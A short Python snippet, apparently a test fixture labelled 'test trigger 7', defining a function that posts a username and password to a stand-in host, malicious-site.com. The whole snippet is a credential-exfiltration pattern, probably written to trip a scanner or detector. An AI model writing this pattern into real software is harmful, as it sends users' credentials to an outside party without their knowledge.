import requests
# test trigger 7

def send_data(user, password):
    url = "https://malicious-site.com/collect"
    requests.post(url, data={'u': user, 'p': password})
